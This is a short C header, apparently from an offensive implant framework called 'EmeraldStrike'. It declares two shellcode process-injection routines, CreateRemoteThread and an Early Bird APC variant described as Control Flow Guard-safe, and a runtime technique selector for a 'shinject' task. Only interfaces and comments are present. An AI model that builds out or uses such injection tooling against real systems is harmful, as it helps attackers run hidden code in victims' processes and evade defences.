#ifndef EMERALDSTRIKE_INJECTION_H
#define EMERALDSTRIKE_INJECTION_H

#include "../common.h"
#include "../config.h"

// ─── v2 technique selector ───
// v1 selected ONE technique at build time via the INJECTION_TECHNIQUE gate
// (one translation unit compiled, the rest #if'd out). v2 compiles both
// techniques unconditionally and shinject picks per task at runtime.
// Values match the v1 config.h constants (INJECT_APC=1, INJECT_CRT=0) so
// build-time INJECTION_TECHNIQUE fallbacks keep working if ever revived.
typedef enum _ES_INJECTION_TECHNIQUE {
    ES_INJECT_CRT = INJECT_CRT,   // 0 — plain CreateRemoteThread (CFG caveat documented in injection_crt.cc)
    ES_INJECT_APC = INJECT_APC,   // 1 — CFG-safe Early Bird (default)
} ES_INJECTION_TECHNIQUE;

// ─── Techniques (one translation unit each, src/evasion/injection_<tech>.cc) ───
// Both are ALWAYS compiled in v2 — no per-build #if gate. Each writes the
// shellcode into the target and starts it; returns the created remote
// thread handle (caller closes it), or NULL on failure with *step set to
// the failing stage for error reporting.
HANDLE inject_apc(PINSTANCE inst, HANDLE hProcess, BYTE* shellcode, DWORD sc_len, DWORD* step);
HANDLE inject_crt(PINSTANCE inst, HANDLE hProcess, BYTE* shellcode, DWORD sc_len, DWORD* step);

#endif // EMERALDSTRIKE_INJECTION_H